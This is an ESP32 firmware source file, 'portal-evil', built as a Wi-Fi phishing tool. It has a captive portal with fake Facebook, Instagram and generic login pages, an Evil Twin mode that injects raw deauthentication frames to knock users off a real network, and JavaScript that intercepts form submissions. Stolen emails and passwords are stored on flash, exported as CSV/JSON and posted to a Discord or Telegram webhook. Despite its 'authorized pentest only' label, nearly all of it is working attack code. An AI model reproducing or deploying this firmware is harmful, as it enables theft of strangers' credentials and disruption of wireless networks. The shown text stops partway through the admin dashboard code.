// portal-evil.ino — Unified ESP32-WROOM Wi-Fi security lab firmware
// Adapted from VEXZORD-M5STICK-S3 (raphntc) for the plain ESP32-WROOM board.
// Educational / authorized pentest use ONLY.
//
// Features:
//   - Captive portal with 8 selectable templates (Facebook, Google, MS, etc.)
//   - Evil Twin: clone a real AP's SSID + deauth the original
//   - Wi-Fi scanner with network selection
//   - Admin dashboard with HTTP Basic Auth
//   - Credential capture with ring buffer + SPIFFS persistence
//   - CSV / JSON export of captured credentials
//   - Settings persistence via NVS (Preferences)
//   - STA uplink + webhook exfil (Discord / Telegram)
//   - Smart Portal (auto-template by Host header)
//   - JS Form Inject (capture all form submissions)
//   - Evil Redirect (302 to custom URL)
//   - MAC randomizer
//   - OTA firmware update
//   - HTTP request logger
//   - API endpoint for status polling

#include <WiFi.h>
#include <esp_wifi.h>
#include <DNSServer.h>
#include <WebServer.h>
#include <Preferences.h>
#include <SPIFFS.h>
#include <Update.h>
#include <HTTPClient.h>
#include <WiFiClientSecure.h>
#include "templates.h"

// Allow raw 802.11 frame injection (deauth)
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

// ---- Default configuration ----
#define SSID_NAME       "Wi-Fi Gratis"
#define SUBTITLE        "Free Internet Service"
#define POST_TITLE      "Validando Acesso..."
#define POST_BODY       "Sua conta esta sendo validada. Aguarde ate 5 minutos.</br>Obrigado."
#define PASS_TITLE      "Credentials"
#define CLEAR_TITLE     "Cleared"
#define ADMIN_USER_DEF  "admin"
#define ADMIN_PASS_DEF  "admin123"

// ---- System constants ----
const byte HTTP_CODE   = 200;
const byte DNS_PORT    = 53;
const byte TICK_TIMER  = 1000;
IPAddress APIP(172, 0, 0, 1);

// ---- LED feedback (set to your GPIO or -1 for none) ----
#define LED_PIN 2

// ---- Portal template count ----
#define PORTAL_TPL_COUNT 8
const char* PORTAL_TPL_NAMES[PORTAL_TPL_COUNT] = {
  "Facebook", "Google", "Microsoft", "Amazon",
  "Instagram", "WinUpdate", "ChromeUpdate", "Generic"
};

// ---- Capture ring buffer ----
#define MAX_CAPTURES 50
#define CAP_FILE     "/captures.log"
#define CAP_TMP      "/captures.tmp"
#define CAP_FILE_MAX 262144
#define CAP_KEEP     400
struct Capture { String email; String pass; unsigned long ts; };
Capture captures[MAX_CAPTURES];
int capNext    = 0;
int storedCount = 0;
int capcount   = 0;

// ---- HTTP Logger ----
#define HTTPLOG_MAX 60
struct HttpLogEntry { String method; String host; String uri; String ua; unsigned long ts; };
HttpLogEntry httpLog[HTTPLOG_MAX];
int httpLogCount = 0;
int httpLogNext  = 0;

// ---- Wi-Fi scanner ----
#define MAX_NETWORKS 16
typedef struct { String ssid; uint8_t ch; uint8_t bssid[6]; int32_t rssi; uint8_t enc; } ScannedNetwork;
ScannedNetwork networks[MAX_NETWORKS];
int networkCount = 0;

// ---- Evil Twin state ----
bool    twinActive  = false;
String  twinSSID;
uint8_t twinBSSID[6];
uint8_t twinChannel = 1;
unsigned long twinDeauthCount = 0;
unsigned long lastDeauth = 0;

// Deauth frame template (26 bytes)
uint8_t deauthFrame[26] = {
  0xC0, 0x00, 0x00, 0x00,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,  // DA: broadcast
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // SA: target AP
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID: target AP
  0x00, 0x00,                           // seq
  0x01, 0x00                            // reason
};

// ---- Global state ----
Preferences prefs;
DNSServer   dnsServer;
WebServer   webServer(80);

bool portalStarted = false;
unsigned long bootTime   = 0;
unsigned long lastTick   = 0;
unsigned long lastScan   = 0;

// LED blink state
int blinkRemaining = 0;
unsigned long lastBlink = 0;
const unsigned long BLINK_INTERVAL = 150;

// ---- Configurable settings (NVS-persisted) ----
String  cfgSsid     = SSID_NAME;
String  adminUser   = ADMIN_USER_DEF;
String  adminPass   = ADMIN_PASS_DEF;
bool    authOn      = true;
uint8_t autoRefresh = 15;
uint8_t portalTemplate = 0;
bool    ledBlinkOn  = true;

// STA uplink + webhook
String  staSSID;
String  staPass;
String  webhookUrl;
bool    webhookOn    = false;
bool    staConnected = false;

// Advanced features
bool    macRandomize = false;
bool    smartPortal  = false;
bool    jsInject     = false;
bool    evilRedirect = false;
String  redirectUrl;

// Lifetime counter persistence
int           lifetimeLast  = 0;
unsigned long lifetimeTimer = 0;

// ---- Utility functions ----

inline void ledInit()  { if (LED_PIN >= 0) { pinMode(LED_PIN, OUTPUT); digitalWrite(LED_PIN, LOW); } }
inline void ledWrite(bool on) { if (LED_PIN >= 0) digitalWrite(LED_PIN, on ? HIGH : LOW); }
inline void startBlink() { blinkRemaining = 6; lastBlink = millis(); ledWrite(true); }

String input(String argName) {
  String a = webServer.arg(argName);
  a = a.substring(0, 200);
  a.replace("&", "&amp;");
  a.replace("<", "&lt;");
  a.replace(">", "&gt;");
  a.replace("\"", "&quot;");
  return a;
}

String rawInput(String argName) {
  return webServer.arg(argName).substring(0, 200);
}

String fmtUptime(unsigned long ms) {
  unsigned long s = ms / 1000;
  char buf[16];
  snprintf(buf, sizeof(buf), "%lu:%02lu:%02lu", s / 3600, (s % 3600) / 60, s % 60);
  return String(buf);
}

String attrEsc(String s) {
  s.replace("&", "&amp;");
  s.replace("\"", "&quot;");
  s.replace("<", "&lt;");
  s.replace(">", "&gt;");
  return s;
}

String csvField(String s) {
  s.replace("\"", "\"\"");
  return "\"" + s + "\"";
}

String jsonStr(String s) {
  s.replace("\\", "\\\\");
  s.replace("\"", "\\\"");
  s.replace("\n", "\\n");
  s.replace("\r", "");
  return "\"" + s + "\"";
}

String bytesToStr(const uint8_t* b, uint32_t size) {
  String str;
  for (uint32_t i = 0; i < size; i++) {
    if (b[i] < 0x10) str += '0';
    str += String(b[i], HEX);
    if (i < size - 1) str += ':';
  }
  return str;
}

static String sanitizeField(String s) {
  s.replace("\t", " ");
  s.replace("\r", " ");
  s.replace("\n", " ");
  return s;
}

// ---- Deauth burst ----

void sendDeauthBurst() {
  if (!twinActive) return;
  static uint16_t seq = 0;
  static const uint8_t reasons[] = { 1, 7, 4 };
  memcpy(deauthFrame + 10, twinBSSID, 6);
  memcpy(deauthFrame + 16, twinBSSID, 6);
  for (int i = 0; i < 6; i++) {
    seq++;
    deauthFrame[22] = (uint8_t)(seq << 4);
    deauthFrame[23] = (uint8_t)(seq >> 4);
    deauthFrame[24] = reasons[i % 3];
    deauthFrame[25] = 0x00;
    deauthFrame[0] = 0xC0;
    esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false);
    deauthFrame[0] = 0xA0;
    esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false);
    twinDeauthCount += 2;
  }
}

// ---- Capture storage ----

void saveLifetime(bool force = false) {
  if (!force && capcount == lifetimeLast) return;
  bool enough = (capcount - lifetimeLast >= 10) || (millis() - lifetimeTimer >= 60000);
  if (!force && !enough) return;
  prefs.begin("portal", false);
  prefs.putInt("lifetime", capcount);
  prefs.end();
  lifetimeLast  = capcount;
  lifetimeTimer = millis();
}

void compactCaptureLog() {
  File f = SPIFFS.open(CAP_FILE, FILE_READ);
  if (!f) return;
  int total = 0;
  while (f.available()) { f.readStringUntil('\n'); total++; }
  f.close();
  int skip = total - CAP_KEEP;
  if (skip <= 0) return;
  File in  = SPIFFS.open(CAP_FILE, FILE_READ);
  File out = SPIFFS.open(CAP_TMP, FILE_WRITE);
  if (!in || !out) { if (in) in.close(); if (out) out.close(); return; }
  int n = 0;
  while (in.available()) {
    String line = in.readStringUntil('\n');
    if (n++ < skip) continue;
    out.print(line); out.print('\n');
  }
  in.close(); out.close();
  SPIFFS.remove(CAP_FILE);
  SPIFFS.rename(CAP_TMP, CAP_FILE);
}

void persistCapture(const String &email, const String &pass, unsigned long ts) {
  File f = SPIFFS.open(CAP_FILE, FILE_APPEND);
  if (!f) return;
  f.print(ts); f.print('\t');
  f.print(sanitizeField(email)); f.print('\t');
  f.print(sanitizeField(pass)); f.print('\n');
  size_t sz = f.size();
  f.close();
  if (sz >= CAP_FILE_MAX) compactCaptureLog();
}

void webhookPost(const String &email, const String &pass);

void addCapture(const String &email, const String &pass) {
  unsigned long ts = millis();
  captures[capNext].email = email;
  captures[capNext].pass  = pass;
  captures[capNext].ts    = ts;
  capNext = (capNext + 1) % MAX_CAPTURES;
  if (storedCount < MAX_CAPTURES) storedCount++;
  capcount++;
  persistCapture(email, pass, ts);
  saveLifetime();
  webhookPost(email, pass);
  if (ledBlinkOn) startBlink();
  Serial.println("[+] Capture #" + String(capcount) + ": " + email);
}

int capIdx(int i) {
  return (capNext - 1 - i + MAX_CAPTURES * 2) % MAX_CAPTURES;
}

int uniqueEmails() {
  int u = 0;
  for (int i = 0; i < storedCount; i++) {
    String a = captures[capIdx(i)].email; a.toLowerCase();
    bool seen = false;
    for (int j = 0; j < i; j++) {
      String b = captures[capIdx(j)].email; b.toLowerCase();
      if (a == b) { seen = true; break; }
    }
    if (!seen) u++;
  }
  return u;
}

void clearCaptures(bool resetLifetime) {
  for (int i = 0; i < MAX_CAPTURES; i++) { captures[i].email = ""; captures[i].pass = ""; captures[i].ts = 0; }
  storedCount = 0;
  capNext = 0;
  SPIFFS.remove(CAP_FILE);
  if (resetLifetime) { capcount = 0; saveLifetime(true); }
}

void loadCapturesFromFlash() {
  storedCount = 0;
  capNext = 0;
  File f = SPIFFS.open(CAP_FILE, FILE_READ);
  if (!f) return;
  while (f.available()) {
    String line = f.readStringUntil('\n');
    line.trim();
    if (line.length() == 0) continue;
    int t1 = line.indexOf('\t');
    int t2 = line.indexOf('\t', t1 + 1);
    if (t1 < 0 || t2 < 0) continue;
    captures[capNext].ts    = strtoul(line.substring(0, t1).c_str(), NULL, 10);
    captures[capNext].email = line.substring(t1 + 1, t2);
    captures[capNext].pass  = line.substring(t2 + 1);
    capNext = (capNext + 1) % MAX_CAPTURES;
    if (storedCount < MAX_CAPTURES) storedCount++;
  }
  f.close();
}

// ---- STA uplink ----

void staConnect() {
  if (staSSID.length() == 0) return;
  WiFi.mode(WIFI_AP_STA);
  WiFi.begin(staSSID.c_str(), staPass.c_str());
  unsigned long t0 = millis();
  while (WiFi.status() != WL_CONNECTED && millis() - t0 < 8000) delay(250);
  staConnected = (WiFi.status() == WL_CONNECTED);
  Serial.println(staConnected ? "[STA] Connected to " + staSSID : "[STA] Connection failed");
}

void staDisconnect() {
  if (staConnected) { WiFi.disconnect(true); staConnected = false; }
  WiFi.mode(WIFI_AP);
}

unsigned long staLastCheck = 0;
void staCheck() {
  if (!webhookOn || staSSID.length() == 0 || !portalStarted) return;
  if ((millis() - staLastCheck) < 15000) return;
  staLastCheck = millis();
  bool up = (WiFi.status() == WL_CONNECTED);
  if (up) { staConnected = true; return; }
  if (staConnected) staConnected = false;
  WiFi.begin(staSSID.c_str(), staPass.c_str());
}

// ---- Webhook exfil ----

void webhookPost(const String &email, const String &pass) {
  if (!webhookOn || webhookUrl.length() == 0 || !staConnected) return;
  String safeEmail = email; safeEmail.replace("\\", "\\\\"); safeEmail.replace("\"", "\\\"");
  String safePass  = pass;  safePass.replace("\\", "\\\\");  safePass.replace("\"", "\\\"");
  String safeSsid  = cfgSsid; safeSsid.replace("\\", "\\\\"); safeSsid.replace("\"", "\\\"");
  String json = "{\"content\":\"";
  json += "\\ud83d\\udce1 **Portal-Evil** \\u2014 new capture\\n";
  json += "**User:** " + safeEmail + "\\n";
  json += "**Pass:** " + safePass + "\\n";
  json += "**SSID:** " + safeSsid + "\\n";
  json += "**Uptime:** " + fmtUptime(millis()) + "\"}";

  WiFiClientSecure sc;
  WiFiClient       wc;
  HTTPClient http;
  if (webhookUrl.startsWith("https://")) {
    sc.setInsecure();
    http.begin(sc, webhookUrl);
  } else {
    http.begin(wc, webhookUrl);
  }
  http.addHeader("Content-Type", "application/json");
  http.POST(json);
  http.end();
}

// ---- Settings persistence ----

void loadSettings() {
  prefs.begin("portal", true);
  cfgSsid        = prefs.getString("ssid", SSID_NAME);
  adminUser      = prefs.getString("auser", ADMIN_USER_DEF);
  adminPass      = prefs.getString("apass", ADMIN_PASS_DEF);
  authOn         = prefs.getBool("auth", true);
  autoRefresh    = prefs.getUChar("refresh", 15);
  portalTemplate = prefs.getUChar("ptpl", 0);
  ledBlinkOn     = prefs.getBool("led", true);
  capcount       = prefs.getInt("lifetime", 0);
  staSSID        = prefs.getString("stassid", "");
  staPass        = prefs.getString("stapass", "");
  webhookUrl     = prefs.getString("whurl", "");
  webhookOn      = prefs.getBool("whon", false);
  macRandomize   = prefs.getBool("macrand", false);
  smartPortal    = prefs.getBool("smartp", false);
  jsInject       = prefs.getBool("jsinj", false);
  evilRedirect   = prefs.getBool("evilrdr", false);
  redirectUrl    = prefs.getString("rdrurl", "");
  prefs.end();
  if (autoRefresh > 120) autoRefresh = 120;
  if (portalTemplate >= PORTAL_TPL_COUNT) portalTemplate = 0;
  if (cfgSsid.length() == 0) cfgSsid = SSID_NAME;
  if (adminUser.length() == 0) adminUser = ADMIN_USER_DEF;
}

void saveSettings() {
  prefs.begin("portal", false);
  prefs.putString("ssid", cfgSsid);
  prefs.putString("auser", adminUser);
  prefs.putString("apass", adminPass);
  prefs.putBool("auth", authOn);
  prefs.putUChar("refresh", autoRefresh);
  prefs.putUChar("ptpl", portalTemplate);
  prefs.putBool("led", ledBlinkOn);
  prefs.putString("stassid", staSSID);
  prefs.putString("stapass", staPass);
  prefs.putString("whurl", webhookUrl);
  prefs.putBool("whon", webhookOn);
  prefs.putBool("macrand", macRandomize);
  prefs.putBool("smartp", smartPortal);
  prefs.putBool("jsinj", jsInject);
  prefs.putBool("evilrdr", evilRedirect);
  prefs.putString("rdrurl", redirectUrl);
  prefs.end();
}

// ---- Auth gate ----

bool requireAuth() {
  if (!authOn) return true;
  if (!webServer.authenticate(adminUser.c_str(), adminPass.c_str())) {
    webServer.requestAuthentication(BASIC_AUTH, "PortalEvil", "Login required");
    return false;
  }
  return true;
}

// ---- Wi-Fi scanning ----

void performScan() {
  int n = WiFi.scanNetworks();
  networkCount = 0;
  if (n > 0) {
    for (int i = 0; i < n && i < MAX_NETWORKS; i++) {
      networks[i].ssid = WiFi.SSID(i);
      networks[i].ch   = WiFi.channel(i);
      networks[i].rssi = WiFi.RSSI(i);
      networks[i].enc  = WiFi.encryptionType(i);
      for (int j = 0; j < 6; j++) networks[i].bssid[j] = WiFi.BSSID(i)[j];
      networkCount++;
    }
  }
  WiFi.scanDelete();
}

// ---- HTTP Logger ----

void logHttpRequest() {
  HttpLogEntry &e = httpLog[httpLogNext];
  e.method = (webServer.method() == HTTP_GET) ? "GET" : "POST";
  e.host   = webServer.hostHeader();
  e.uri    = webServer.uri();
  e.ua     = webServer.header("User-Agent");
  e.ts     = millis();
  httpLogNext = (httpLogNext + 1) % HTTPLOG_MAX;
  if (httpLogCount < HTTPLOG_MAX) httpLogCount++;
}

// ---- MAC randomizer ----

void randomizeMAC() {
  uint8_t mac[6];
  esp_fill_random(mac, 6);
  mac[0] = (mac[0] & 0xFE) | 0x02;
  esp_wifi_set_mac(WIFI_IF_AP, mac);
}

// ---- Portal template selection ----

String tplFacebook() {
  return
    "<!DOCTYPE html><html lang=\"pt-br\"><head>"
    "<meta charset=\"UTF-8\"><meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<style>"
    "*{box-sizing:border-box;text-decoration:none}"
    "body{display:flex;flex-direction:row;justify-content:center;align-items:center;margin-top:40px;font-family:Helvetica,sans-serif;background:#F3F2F2}"
    "div#corpo h1{text-align:center;color:#4169e1;font-size:50px}"
    "div#login{border-radius:6px;width:350px;box-shadow:0 2px 4px rgba(0,0,0,.3),0 8px 16px rgba(0,0,0,.3)}"
    "div#login form{padding:16px;background:#fff;border-radius:8px}"
    "div#login a{padding-left:80px;margin-top:16px;display:block}"
    "div#login p{text-align:center;font-size:16px;margin-top:5px}"
    "div#login input{width:100%;margin-bottom:10px;padding:16px;border-radius:6px;border:1px solid #c3c5c9}"
    "div#login input[placeholder]{font-size:16px;opacity:50%}"
    "div#login button{background-color:#4169e1;border-radius:8px;border:1px solid white;width:100%;padding:15px;color:white;font-size:16px;font-weight:bold;cursor:pointer}"
    "</style><title>Facebook</title></head><body>"
    "<div id=\"corpo\"><h1>facebook</h1><div id=\"login\">"
    "<form method=\"POST\" action=\"/post\">"
    "<p>Entrar no Facebook</p>"
    "<input type=\"email\" name=\"email\" placeholder=\"Email ou telefone\" required>"
    "<input type=\"password\" name=\"password\" placeholder=\"Senha\" required>"
    "<button type=\"submit\">Entrar</button>"
    "<a href=\"#\">Esqueceu a senha?</a>"
    "</form></div></div></body></html>";
}

String tplInstagram() {
  return
    "<!DOCTYPE html><html lang=\"pt-br\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1.0\">"
    "<title>Instagram</title><style>"
    "*{box-sizing:border-box;font-family:-apple-system,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;margin:0}"
    "body{background:#fafafa;display:flex;flex-direction:column;align-items:center;padding:34px 16px;color:#262626}"
    ".card{width:100%;max-width:350px;background:#fff;border:1px solid #dbdbdb;border-radius:3px;padding:38px 40px 22px;text-align:center}"
    ".logo{font-family:'Segoe Script',cursive;font-size:44px;margin:6px 0 30px;font-weight:500}"
    "input{width:100%;padding:10px 9px;margin:4px 0;background:#fafafa;border:1px solid #dbdbdb;border-radius:3px;font-size:13px}"
    "button.in{width:100%;margin-top:10px;background:#0095f6;color:#fff;border:0;border-radius:8px;padding:8px;font-size:14px;font-weight:600;cursor:pointer}"
    ".div{display:flex;align-items:center;margin:18px 0}.div span{flex:1;height:1px;background:#dbdbdb}"
    ".div b{margin:0 18px;color:#8e8e8e;font-size:13px;font-weight:600}"
    ".forgot{display:block;margin-top:14px;color:#00376b;font-size:12px;text-decoration:none}"
    "</style></head><body>"
    "<div class=\"card\">"
    "<div class=\"logo\">Instagram</div>"
    "<form method=\"POST\" action=\"/post\">"
    "<input type=\"text\" name=\"email\" placeholder=\"Telefone, nome de usu&aacute;rio ou e-mail\" required>"
    "<input type=\"password\" name=\"password\" placeholder=\"Senha\" required>"
    "<button class=\"in\" type=\"submit\">Entrar</button>"
    "</form>"
    "<div class=\"div\"><span></span><b>OU</b><span></span></div>"
    "<a class=\"forgot\" href=\"#\">Esqueceu a senha?</a>"
    "</div></body></html>";
}

String tplGeneric() {
  return
    "<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
    "<style>"
    "*{margin:0;padding:0;box-sizing:border-box}"
    "body{font-family:'Segoe UI',sans-serif;background:#f5f5f5;display:flex;justify-content:center;align-items:center;min-height:100vh}"
    ".box{background:#fff;border-radius:12px;padding:40px;max-width:420px;width:90%;box-shadow:0 4px 20px rgba(0,0,0,.1)}"
    "h1{font-size:22px;text-align:center;margin-bottom:8px;color:#333}"
    "p{font-size:14px;color:#666;text-align:center;margin-bottom:24px}"
    "input{width:100%;padding:12px;margin:6px 0;border:1px solid #ddd;border-radius:6px;font-size:14px}"
    "button{width:100%;padding:12px;background:#0066ff;color:#fff;border:0;border-radius:6px;font-size:15px;font-weight:600;cursor:pointer;margin-top:12px}"
    "button:hover{background:#0052cc}"
    "</style><title>" + attrEsc(cfgSsid) + "</title></head><body>"
    "<div class=\"box\">"
    "<h1>&#128274; " + attrEsc(cfgSsid) + "</h1>"
    "<p>Sign in to access the network.</p>"
    "<form method=\"POST\" action=\"/post\">"
    "<input type=\"email\" name=\"email\" placeholder=\"Email\" required>"
    "<input type=\"password\" name=\"password\" placeholder=\"Password\" required>"
    "<button type=\"submit\">Sign In</button>"
    "</form></div></body></html>";
}

String templateByIndex(int idx) {
  switch (idx) {
    case 1:  return String(TPL_GOOGLE);
    case 2:  return String(TPL_MICROSOFT);
    case 3:  return String(TPL_AMAZON);
    case 4:  return tplInstagram();
    case 5:  return String(TPL_WINUPDATE);
    case 6:  return String(TPL_CHROMEUPDATE);
    case 7:  return tplGeneric();
    default: return tplFacebook();
  }
}

int smartTemplateForHost(const String &host) {
  String h = host; h.toLowerCase();
  if (h.indexOf("google") >= 0 || h.indexOf("gmail") >= 0) return 1;
  if (h.indexOf("microsoft") >= 0 || h.indexOf("outlook") >= 0 || h.indexOf("live") >= 0) return 2;
  if (h.indexOf("amazon") >= 0 || h.indexOf("aws") >= 0) return 3;
  if (h.indexOf("instagram") >= 0) return 4;
  if (h.indexOf("facebook") >= 0 || h.indexOf("fb.") >= 0) return 0;
  if (h.indexOf("update") >= 0 || h.indexOf("download") >= 0) return 5;
  return -1;
}

// JS Inject snippet
static const char JS_INJECT_SNIPPET[] =
  "<script>"
  "document.addEventListener('submit',function(e){"
    "var f=e.target,d=new FormData(f);"
    "if(!f.action||f.action.indexOf('/post')<0){"
      "var x=new XMLHttpRequest();"
      "x.open('POST','/post',true);"
      "x.setRequestHeader('Content-Type','application/x-www-form-urlencoded');"
      "var p=[];d.forEach(function(v,k){p.push(encodeURIComponent(k)+'='+encodeURIComponent(v))});"
      "x.send(p.join('&'));"
    "}"
  "},true);"
  "</script>";

String injectJs(const String &page) {
  if (!jsInject) return page;
  int pos = page.lastIndexOf("</body>");
  if (pos < 0) pos = page.lastIndexOf("</html>");
  if (pos < 0) return page + String(JS_INJECT_SNIPPET);
  return page.substring(0, pos) + String(JS_INJECT_SNIPPET) + page.substring(pos);
}

String portalIndex() {
  String page;
  if (smartPortal) {
    String host = webServer.hostHeader();
    int tpl = smartTemplateForHost(host);
    page = (tpl >= 0) ? templateByIndex(tpl) : templateByIndex(portalTemplate);
  } else {
    page = templateByIndex(portalTemplate);
  }
  return injectJs(page);
}

String posted() {
  addCapture(rawInput("email"), rawInput("password"));
  return
    "<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
    "<style>body{font-family:'Segoe UI',sans-serif;display:flex;justify-content:center;align-items:center;min-height:100vh;background:#f5f5f5}"
    ".box{background:#fff;border-radius:12px;padding:40px;max-width:400px;text-align:center;box-shadow:0 4px 20px rgba(0,0,0,.1)}"
    "h2{color:#333;margin-bottom:12px}p{color:#666;font-size:14px}"
    "</style></head><body><div class=\"box\">"
    "<h2>" POST_TITLE "</h2><p>" POST_BODY "</p>"
    "</div></body></html>";
}

String clear() {
  clearCaptures(false);
  return
    "<!DOCTYPE html><html><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
    "<style>body{font-family:sans-serif;display:flex;justify-content:center;align-items:center;min-height:100vh;background:#f5f5f5}"
    ".box{background:#fff;border-radius:12px;padding:40px;text-align:center;box-shadow:0 4px 20px rgba(0,0,0,.1)}"
    "a{color:#0066ff}</style></head><body><div class=\"box\">"
    "<h2>Credentials cleared.</h2><p><a href=\"/admin\">Back to dashboard</a></p>"
    "</div></body></html>";
}

// ---- CSV / JSON export (streamed from flash) ----

void sendCsvExport() {
  webServer.setContentLength(CONTENT_LENGTH_UNKNOWN);
  webServer.sendHeader("Content-Disposition", "attachment; filename=captures.csv");
  webServer.send(HTTP_CODE, "text/csv", "");
  webServer.sendContent("index,email,password,uptime,ms\r\n");
  File f = SPIFFS.open(CAP_FILE, FILE_READ);
  if (f) {
    int idx = 0;
    while (f.available()) {
      String line = f.readStringUntil('\n'); line.trim();
      if (line.length() == 0) continue;
      int t1 = line.indexOf('\t');
      int t2 = line.indexOf('\t', t1 + 1);
      if (t1 < 0 || t2 < 0) continue;
      String ts = line.substring(0, t1);
      String email = line.substring(t1 + 1, t2);
      String pass = line.substring(t2 + 1);
      idx++;
      webServer.sendContent(String(idx) + "," + csvField(email) + "," + csvField(pass) +
        "," + csvField(fmtUptime(strtoul(ts.c_str(), NULL, 10))) + "," + ts + "\r\n");
    }
    f.close();
  }
  webServer.sendContent("");
}

void sendJsonExport() {
  webServer.setContentLength(CONTENT_LENGTH_UNKNOWN);
  webServer.sendHeader("Content-Disposition", "attachment; filename=captures.json");
  webServer.send(HTTP_CODE, "application/json", "");
  webServer.sendContent("{\"ssid\":" + jsonStr(cfgSsid) +
    ",\"stored\":" + String(storedCount) +
    ",\"lifetime\":" + String(capcount) +
    ",\"uptime_ms\":" + String(millis()) +
    ",\"captures\":[");
  File f = SPIFFS.open(CAP_FILE, FILE_READ);
  bool first = true;
  if (f) {
    while (f.available()) {
      String line = f.readStringUntil('\n'); line.trim();
      if (line.length() == 0) continue;
      int t1 = line.indexOf('\t');
      int t2 = line.indexOf('\t', t1 + 1);
      if (t1 < 0 || t2 < 0) continue;
      webServer.sendContent(String(first ? "" : ",") +
        "{\"email\":" + jsonStr(line.substring(t1 + 1, t2)) +
        ",\"password\":" + jsonStr(line.substring(t2 + 1)) +
        ",\"ms\":" + line.substring(0, t1) + "}");
      first = false;
    }
    f.close();
  }
  webServer.sendContent("]}");
}

// ---- Dashboard CSS (shared between admin and settings) ----

static const char DASH_CSS[] =
  ":root{--bg:#0d1117;--card:#161b22;--line:#30363d;--txt:#e6edf3;--mut:#8b949e;--accent:#2f81f7;--ok:#3fb950;--danger:#f85149}"
  "*{margin:0;padding:0;box-sizing:border-box}"
  "body{font-family:-apple-system,'Segoe UI',Roboto,sans-serif;background:var(--bg);color:var(--txt);font-size:15px;line-height:1.5}"
  ".top{background:linear-gradient(135deg,#161b22,#0d1117);border-bottom:1px solid var(--line);padding:20px 24px;text-align:center}"
  ".top h1{font-size:22px;margin-bottom:4px}"
  ".top p{color:var(--mut);font-size:13px}"
  ".wrap{max-width:720px;margin:16px auto;padding:0 16px}"
  ".card{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:20px;margin:0 0 16px}"
  ".sec{font-size:16px;font-weight:700;margin-bottom:14px;padding-bottom:8px;border-bottom:1px solid var(--line)}"
  ".tiles{display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:10px;margin-bottom:16px}"
  ".tile{background:var(--card);border:1px solid var(--line);border-radius:10px;padding:14px;text-align:center}"
  ".tile .k{font-size:11px;color:var(--mut);text-transform:uppercase;letter-spacing:.5px}"
  ".tile .v{font-size:22px;font-weight:700;margin-top:4px}"
  ".tile .v.red{color:var(--danger)}"
  ".row{display:flex;justify-content:space-between;align-items:center;padding:8px 0;border-bottom:1px solid var(--line);font-size:14px}"
  ".row:last-child{border-bottom:0}"
  ".row .l{color:var(--mut)}"
  ".row .r{font-weight:600}"
  ".on{color:var(--ok)}"
  ".off{color:var(--danger)}"
  "table{width:100%;border-collapse:collapse;font-size:13px}"
  "th{text-align:left;padding:8px;border-bottom:2px solid var(--line);color:var(--mut);font-size:11px;text-transform:uppercase;letter-spacing:.5px}"
  "td{padding:8px;border-bottom:1px solid var(--line)}"
  "td code{background:var(--bg);padding:2px 6px;border-radius:4px;font-size:12px;color:var(--danger)}"
  ".bar{display:flex;gap:10px;margin:16px 0 0;flex-wrap:wrap}"
  ".btn{display:inline-block;padding:10px 18px;border-radius:10px;border:1px solid var(--line);background:var(--card);color:var(--txt);text-decoration:none;font-size:14px;cursor:pointer;font-weight:600}"
  ".btn.primary{background:var(--accent);border-color:var(--accent);color:#fff}"
  ".btn.danger{background:var(--danger);border-color:var(--danger);color:#fff}"
  ".btn:hover{opacity:.85}"
  "input[type=text],input[type=password],input[type=number],select{width:100%;padding:10px;background:var(--bg);border:1px solid var(--line);border-radius:8px;color:var(--txt);font-size:14px;margin-top:4px}"
  "input:focus,select:focus{outline:none;border-color:var(--accent)}"
  ".hint{color:var(--mut);font-size:12px;margin:6px 0 0}"
  ".frow{margin-bottom:14px}"
  ".frow label{display:block;color:var(--mut);font-size:12px;text-transform:uppercase;letter-spacing:.5px;margin-bottom:4px}"
  ".chk{display:flex;align-items:flex-start;gap:8px;margin:8px 0}"
  ".chk input[type=checkbox]{margin-top:3px}"
  ".chk .sub{display:block;color:var(--mut);font-size:12px;margin-top:2px}"
  ".saved{background:rgba(63,185,80,.15);border:1px solid var(--ok);color:#8ff0c4;padding:10px 14px;border-radius:10px;margin:0 0 16px;font-size:14px}"
  ".empty{color:var(--mut);text-align:center;padding:24px;font-style:italic}";

// ---- Admin dashboard page ----

String dashboardPage() {
  int clients = WiFi.softAPgetStationNum();
  String h = "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1.0\">";
  if (autoRefresh > 0) h += "<meta http-equiv=\"refresh\" content=\"" + String(autoRefresh) + "\">";
  h += "<title>" + attrEsc(cfgSsid) + " :: Dashboard</title><style>" + String(DASH_CSS) + "</style></head><body>";
  h += "<div class=\"top\"><h1>&#128123; Portal-Evil Dashboard</h1><p>ESP32-WROOM &middot; " + attrEsc(cfgSsid) + "</p></div>";
  h += "<div class=\"wrap\">";

  // Stat tiles
  h += "<div class=\"tiles\">";
  h += "<div class=\"tile\"><div class=\"k\">&#128123; Captures</div><div class=\"v red\">" + String(capcount) + "</div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#128100; Clients</div><div class=\"v\">" + String(clients) + "</div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#128338; Uptime</div><div class=\"v\">" + fmtUptime(millis()) + "</div></div>";
  h += "<div class=\"tile\"><div class=\"k\">&#128268; Heap</div><div class=\"v\">" + String(ESP.getFreeHeap() / 1024) + " KB</div></div>";
  h += "</div>";

  // Status card
  h += "<div class=\"card\"><div class=\"sec\">&#128225; Status</div>";
